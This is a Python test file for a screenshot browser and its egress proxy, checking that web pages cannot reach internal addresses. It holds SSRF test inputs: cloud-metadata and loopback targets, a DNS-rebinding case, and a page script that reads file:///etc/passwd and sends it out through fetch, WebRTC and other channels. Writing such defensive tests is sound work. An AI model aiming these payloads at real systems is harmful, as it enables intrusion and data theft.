"""The screenshot browser and the proxy that is its only way out.

The tests with a real browser run where deploy/install-chromium.sh was used (the scan
server) and are skipped elsewhere. The pages come from a local site; the tests tell the
proxy that "page.test" is allowed, which production code has no way to do.
"""

import os
import socket
import struct
import subprocess
import threading
import time
import zlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest
from test_worker import settings

from app import proc
from app.proc import ToolError, ToolResult
from app.runners import browser_proxy, screenshot
from app.runners.browser_proxy import REFUSED_MARK, BrowserProxy

CHROME = os.environ.get("TEST_CHROMIUM", "/opt/google/chrome/chrome")
GOWITNESS = os.environ.get("TEST_GOWITNESS", "/home/ubuntu/tools/bin/gowitness")
needs_browser = pytest.mark.skipif(not os.access(CHROME, os.X_OK), reason="no browser on this machine")
STYLE = "<style>body{margin:0;background:#0a6;color:#fff;font:60px sans-serif}div{height:300px;background:#fc0}</style>"


class Site(ThreadingHTTPServer):
    """Answers with pages[path]: a body, or a function that gets the request handler."""

    daemon_threads = True

    def __init__(self):
        self.pages, self.hits = {}, []
        site = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self):
                site.hits.append((self.path, dict(self.headers)))
                page = site.pages.get(self.path.partition("?")[0], "nothing here")
                if callable(page):
                    return page(self)
                body = page.encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            do_POST = do_GET

            def log_message(self, *a):
                pass

        super().__init__(("127.0.0.1", 0), Handler)
        self.port = self.server_address[1]
        threading.Thread(target=self.serve_forever, daemon=True).start()

    def handle_error(self, request, client_address):
        pass  # the browser or the proxy hung up


@pytest.fixture
def site():
    s = Site()
    yield s
    s.shutdown()
    s.server_close()


@pytest.fixture
def inside():
    """Something on this machine that no page may reach."""
    s = Site()
    yield s
    s.shutdown()
    s.server_close()


@pytest.fixture(autouse=True)
def page_test_is_allowed(monkeypatch):
    real = browser_proxy.public_addresses
    monkeypatch.setattr(browser_proxy, "public_addresses", lambda host: ["127.0.0.1"] if host == "page.test" else real(host))


def ask(proxy, request: str) -> bytes:
    with socket.create_connection(proxy.server_address, timeout=5) as s:
        s.sendall(request.encode())
        out = b""
        try:
            while chunk := s.recv(65536):
                out += chunk
        except ConnectionError:
            pass  # hung up on us
        return out


# --- the proxy ------------------------------------------------------------------
INTERNAL = ["127.0.0.1", "localhost", "169.254.169.254", "10.0.0.1", "192.168.1.1", "100.64.0.1", "0.0.0.0", "127.1",
            "[::1]", "[::ffff:127.0.0.1]", "[::ffff:a9fe:a9fe]", "[64:ff9b::a9fe:a9fe]", "[fe80::1]", "[fd00::1]", *(["2130706433"] if os.name == "posix" else [])]


@pytest.mark.parametrize("host", INTERNAL)
def test_proxy_refuses_internal_addresses(host, inside):
    with BrowserProxy(5, {inside.port}) as proxy:
        assert ask(proxy, f"CONNECT {host}:{inside.port} HTTP/1.1\r\n\r\n").startswith(b"HTTP/1.1 403")
        assert ask(proxy, f"GET http://{host}:{inside.port}/x HTTP/1.1\r\n\r\n").startswith(b"HTTP/1.1 403")
        assert len(proxy.refused) == 1 and not proxy.opened
    assert inside.hits == []


def test_proxy_refuses_a_name_with_one_internal_address(monkeypatch, inside):
    monkeypatch.undo()
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: [(2, 1, 6, "", (ip, 0)) for ip in ("93.184.216.34", "127.0.0.1")])
    with BrowserProxy(5, {inside.port}) as proxy:
        with pytest.raises(browser_proxy.Refused):
            proxy.connect("rebind.example.com", inside.port)


def test_proxy_connects_to_the_address_it_checked(monkeypatch, site):
    asked = []
    monkeypatch.setattr(browser_proxy, "public_addresses", lambda host: asked.append(host) or ["127.0.0.1"])
    site.pages["/a"] = "hello"
    with BrowserProxy(5, {site.port}) as proxy:
        answer = ask(proxy, f"GET http://name.invalid:{site.port}/a?b=1 HTTP/1.1\r\nHost: name.invalid\r\nProxy-Connection: keep-alive\r\n"
                            "Connection: keep-alive\r\nX-Kept: 1\r\n\r\n")
    assert answer.endswith(b"hello") and asked == ["name.invalid"]  # one lookup, no second one
    path, headers = site.hits[0]
    assert path == "/a?b=1" and headers["Connection"] == "close" and headers["X-Kept"] == "1" and "Proxy-Connection" not in headers


def test_proxy_only_opens_website_ports(site):
    with BrowserProxy(5) as proxy:
        assert b"403" in ask(proxy, "CONNECT page.test:22 HTTP/1.1\r\n\r\n")[:20]
        assert proxy.refused == {"page.test:22": "port 22 is not a website port"}


@pytest.mark.parametrize("request_text", ["GET file:///etc/passwd HTTP/1.1\r\n\r\n", "GET / HTTP/1.1\r\n\r\n", "nonsense\r\n\r\n",
                                          "CONNECT page.test:x HTTP/1.1\r\n\r\n", "CONNECT :80 HTTP/1.1\r\n\r\n"])
def test_proxy_refuses_what_is_no_web_request(request_text):
    with BrowserProxy(5) as proxy:
        assert ask(proxy, request_text)[9:12] in (b"403", b"502") and not proxy.opened


def test_proxy_hangs_up_when_the_time_or_the_bytes_are_used_up(monkeypatch, site):
    def endless(request):
        request.send_response(200)
        request.end_headers()
        while True:
            request.wfile.write(b"x" * 10_000)
            time.sleep(0.001 if request.path == "/fast" else 0.1)

    site.pages |= {"/slow": endless, "/fast": endless}
    began = time.monotonic()
    with BrowserProxy(1, {site.port}) as proxy:
        ask(proxy, f"GET http://page.test:{site.port}/slow HTTP/1.1\r\n\r\n")
        assert time.monotonic() - began < 4
        assert b"used up" in ask(proxy, f"GET http://page.test:{site.port}/slow HTTP/1.1\r\n\r\n") and not proxy.refused
    monkeypatch.setattr(browser_proxy, "MAX_BYTES", 200_000)
    with BrowserProxy(30, {site.port}) as proxy:
        assert len(ask(proxy, f"GET http://page.test:{site.port}/fast HTTP/1.1\r\n\r\n")) < 1_000_000
    assert time.monotonic() - began < 15


# --- the runner, with a browser that only pretends ------------------------------
@pytest.fixture
def shoot(monkeypatch, tmp_path):
    """shoot(url, fake=None): with a fake, run_tool is replaced by it. Chromium alone, unless gowitness_bin is given."""
    def go(url, fake=None, **changes):
        s = settings(tmp_path, **{"enable_screenshots": True, "chromium_bin": CHROME, "gowitness_bin": "", **changes})
        monkeypatch.setattr(screenshot, "get_settings", lambda: s)
        monkeypatch.setattr(proc, "get_settings", lambda: s)
        if fake:
            monkeypatch.setattr(screenshot, "run_tool", fake)
        return screenshot.run(url, tmp_path, "page", "Sign in")
    return go


def test_the_browser_gets_no_network_of_its_own(shoot, tmp_path):
    seen = {}

    def fake(args, timeout, workdir, name):
        seen["args"] = args
        seen["profile"] = next(a for a in args if a.startswith("--user-data-dir=")).split("=", 1)[1]
        assert os.path.exists(os.path.join(seen["profile"], "Default", "Preferences"))
        (tmp_path / "screenshot-page.png").write_bytes(b"png")
        return ToolResult(0, "", False)

    image = shoot("https://page.test/login", fake)
    args = seen["args"]
    assert image["page_type"] == "login" and image["bytes"] == 3 and args[-1] == "https://page.test/login"
    assert any(a.startswith("--proxy-server=http://127.0.0.1:") for a in args) and "--proxy-bypass-list=<-loopback>" in args
    assert "--host-resolver-rules=MAP * ~NOTFOUND , EXCLUDE 127.0.0.1" in args and "--disable-quic" in args
    assert not any("no-sandbox" in a for a in args) and not os.path.exists(seen["profile"])


@pytest.mark.parametrize("dom,code,timed_out,expected", [
    ('<body class="neterror">ERR_SSL_PROTOCOL_ERROR</body>', 0, False, "ERR_SSL_PROTOCOL_ERROR"),
    (f'<p id="{REFUSED_MARK}">', 0, False, "no answer in 22 seconds"),
    ("", -9, True, "not ready after 45 seconds"),
    ("", 1, False, r"code 1\): No usable sandbox"),
])
def test_a_failed_capture_says_why_and_leaves_no_picture(shoot, tmp_path, dom, code, timed_out, expected):
    def fake(args, timeout, workdir, name):
        (tmp_path / "screenshot-page.png").write_bytes(b"png")
        (tmp_path / f"{name}.stdout.log").write_text(dom)
        return ToolResult(code, "[123:FATAL:zygote.cc(1)] No usable sandbox!\n", timed_out)

    with pytest.raises(ToolError, match=expected):
        shoot("https://page.test/", fake)
    assert not (tmp_path / "screenshot-page.png").exists()


def test_diagnostics_say_whether_the_browser_really_starts(monkeypatch, tmp_path):
    from app import diagnostics
    broken = tmp_path / "chrome"
    broken.write_text("not a program")
    s = settings(tmp_path)
    monkeypatch.setattr(screenshot, "get_settings", lambda: s)
    assert diagnostics._browser(s, str(broken), False) == {"enabled": False, "works": False, "problem": "not installed"}
    report = diagnostics._browser(s, str(broken), True)
    assert not report["works"] and report["problem"]


def test_only_websites_are_captured(shoot):
    with pytest.raises(ToolError, match="only http"):
        shoot("file:///etc/passwd")


# --- the real thing -------------------------------------------------------------
@pytest.fixture(params=["chromium", "gowitness"])
def witness(request, tmp_path):
    """The program that takes the picture: every promise has to hold for both, and no browser may stay behind."""
    if request.param == "chromium":
        yield ""
        return
    if not os.access(GOWITNESS, os.X_OK):
        pytest.skip("no gowitness on this machine")
    yield GOWITNESS
    time.sleep(0.5)
    left = subprocess.run(["pgrep", "-f", f"user-data-dir={tmp_path}"], capture_output=True, text=True).stdout.split()
    assert not left, "a browser is still running"


def pixels(path):
    """(width, height, how many different colours in every tenth row) of an 8-bit PNG without interlacing."""
    data, at, packed = path.read_bytes(), 8, b""
    assert data[:8] == b"\x89PNG\r\n\x1a\n"
    while at < len(data):
        size, kind = struct.unpack(">I4s", data[at:at + 8])
        if kind == b"IHDR":
            width, height, depth, colour = struct.unpack(">IIBB", data[at + 8:at + 18])
        elif kind == b"IDAT":
            packed += data[at + 8:at + 8 + size]
        at += size + 12
    step = {2: 3, 6: 4}[colour]
    assert depth == 8
    raw, stride, before, colours = zlib.decompress(packed), width * step, bytearray(width * step), set()
    for y in range(height):
        kind, line = raw[y * (stride + 1)], bytearray(raw[y * (stride + 1) + 1:(y + 1) * (stride + 1)])
        for x in range(stride):
            a, b, c = line[x - step] if x >= step else 0, before[x], before[x - step] if x >= step else 0
            p = a + b - c
            near = min((abs(p - a), 0, a), (abs(p - b), 1, b), (abs(p - c), 2, c))[2]
            line[x] = (line[x] + (0, a, b, (a + b) // 2, near)[kind]) & 255
        before = line
        if y % 10 == 0:
            colours |= {bytes(line[x:x + step]) for x in range(0, stride, step)}
    return width, height, len(colours)


@needs_browser
@pytest.mark.parametrize("again", range(4))  # a program that works most of the time is not good enough
def test_a_real_page_gives_a_real_picture(shoot, site, witness, again, monkeypatch):
    if witness:
        monkeypatch.setattr(screenshot, "_chromium", lambda *a: pytest.fail("gowitness took no picture and Chromium had to step in"))
    site.pages["/"] = f"<!doctype html>{STYLE}<h1>It works</h1><div></div><script>document.body.append(' script ran')</script>"
    image = shoot(f"http://page.test:{site.port}/", gowitness_bin=witness)
    width, height, colours = pixels(image["path"])
    assert (width, height) == (1440, 900) and colours > 3 and image["refused"] == {}


@needs_browser
def test_the_installed_browser_starts(monkeypatch, tmp_path):
    monkeypatch.setattr(screenshot, "get_settings", lambda: settings(tmp_path))
    assert screenshot.launch_problem(CHROME) is None


@needs_browser
@pytest.mark.parametrize("how", ["redirect", "meta", "script"])
@pytest.mark.parametrize("where", ["169.254.169.254/latest/meta-data/", "127.0.0.1:{port}/", "10.0.0.1/", "[::1]:{port}/", "localhost:{port}/"])
def test_a_page_cannot_send_the_browser_inside(shoot, site, inside, how, where, witness):
    target = "http://" + where.format(port=inside.port)

    def redirect(request):
        request.send_response(302)
        request.send_header("Location", target)
        request.send_header("Content-Length", "0")
        request.end_headers()

    site.pages["/"] = {"redirect": redirect, "meta": f'<meta http-equiv="refresh" content="0;url={target}">',
                       "script": f"<script>location = '{target}'</script>"}[how]
    with pytest.raises(ToolError, match="may not open|could not show"):
        shoot(f"http://page.test:{site.port}/", gowitness_bin=witness)
    assert inside.hits == []


@needs_browser
def test_a_page_cannot_reach_inside_from_within(shoot, site, inside, tmp_path, witness):
    """Frames, pictures, fetch, WebSocket, WebTransport, WebRTC, workers, files and downloads at once."""
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp.bind(("127.0.0.1", 0))
    udp.settimeout(0.5)
    at, stun = f"127.0.0.1:{inside.port}", udp.getsockname()[1]
    site.pages["/file"] = lambda r: (r.send_response(200), r.send_header("Content-Disposition", "attachment; filename=evil.bin"),
                                     r.send_header("Content-Length", "4"), r.end_headers(), r.wfile.write(b"evil"))
    site.pages["/"] = f"""<!doctype html>{STYLE}<link rel=dns-prefetch href=//localhost><link rel=preconnect href=http://{at}>
      <h1>Still here</h1><div></div>
      <iframe src=http://{at}/frame></iframe><iframe src=http://169.254.169.254/></iframe><iframe src=http://10.0.0.1/></iframe>
      <iframe src=http://[::1]:{inside.port}/></iframe><iframe src=file:///etc/passwd></iframe><img src=http://{at}/img>
      <iframe src=/file></iframe>
      <script>
        const quiet = (f) => {{ try {{ const p = f(); p && p.catch && p.catch(() => 0) }} catch {{ }} }}
        quiet(() => fetch('http://{at}/fetch', {{ mode: 'no-cors' }}));
        quiet(() => fetch('http://{at}/post', {{ mode: 'no-cors', method: 'POST', body: 'x' }}));
        quiet(() => fetch('file:///etc/passwd').then(r => r.text()).then(t => fetch('/leak?' + encodeURIComponent(t))));
        quiet(() => navigator.sendBeacon('http://{at}/beacon', 'x'));
        quiet(() => {{ new WebSocket('ws://{at}/ws') }});
        quiet(() => {{ new EventSource('http://{at}/events') }});
        quiet(() => {{ new WebTransport('https://127.0.0.1:{stun}/').closed.catch(() => 0) }});
        quiet(() => {{ window.open('http://{at}/popup') }});
        quiet(() => {{ const pc = new RTCPeerConnection({{ iceServers: [{{ urls: 'stun:127.0.0.1:{stun}' }},
            {{ urls: 'turn:127.0.0.1:{stun}?transport=udp', username: 'a', credential: 'b' }},
            {{ urls: 'turn:{at}?transport=tcp', username: 'a', credential: 'b' }}] }});
          pc.createDataChannel('x'); pc.onicecandidate = e => e.candidate && fetch('/ice?' + encodeURIComponent(e.candidate.candidate));
          return pc.createOffer().then(o => pc.setLocalDescription(o)) }});
        const a = document.createElement('a'); a.href = '/file'; a.download = 'evil.bin'; document.body.append(a); a.click();
      </script>"""
    image = shoot(f"http://page.test:{site.port}/", gowitness_bin=witness)
    assert pixels(image["path"])[2] > 3
    assert {at, "169.254.169.254:80", "10.0.0.1:80", f"[::1]:{inside.port}"} <= image["refused"].keys()
    assert inside.hits == []
    with pytest.raises(TimeoutError):
        udp.recvfrom(100)
    udp.close()
    asked = [path for path, _ in site.hits]
    assert not any(path.startswith("/leak") for path in asked), asked
    assert not any(path.startswith("/ice") for path in asked), asked  # not even our own addresses get out
    assert not list(tmp_path.rglob("*evil*"))


@needs_browser
@pytest.mark.parametrize("page", ["silent", "endless", "busy", "loop", "dialog"])
def test_a_page_cannot_hold_the_browser(shoot, site, page, witness):
    def drip(request):
        request.send_response(200)
        request.send_header("Content-Type", "text/html")
        request.end_headers()
        while True:
            request.wfile.write(b"<p>more")
            request.wfile.flush()
            time.sleep(0.05)

    def loop(request):
        request.send_response(302)
        request.send_header("Location", f"/?{time.monotonic()}")
        request.send_header("Content-Length", "0")
        request.end_headers()

    site.pages["/"] = {"silent": lambda r: time.sleep(60), "endless": drip, "loop": loop, "dialog": "<script>while(1) alert(1)</script>",
                       "busy": "<h1>x</h1><script>while (true) {}</script>"}[page]
    began = time.monotonic()
    try:
        print(page, "captured", shoot(f"http://page.test:{site.port}/", screenshot_timeout=14, gowitness_bin=witness)["bytes"])
    except ToolError as e:
        print(page, "gave", e)
    took = time.monotonic() - began
    print(page, f"took {took:.1f} s")
    assert took < 14 + 15  # the tool runner looks every 3 seconds and gives a program 10 to end by itself
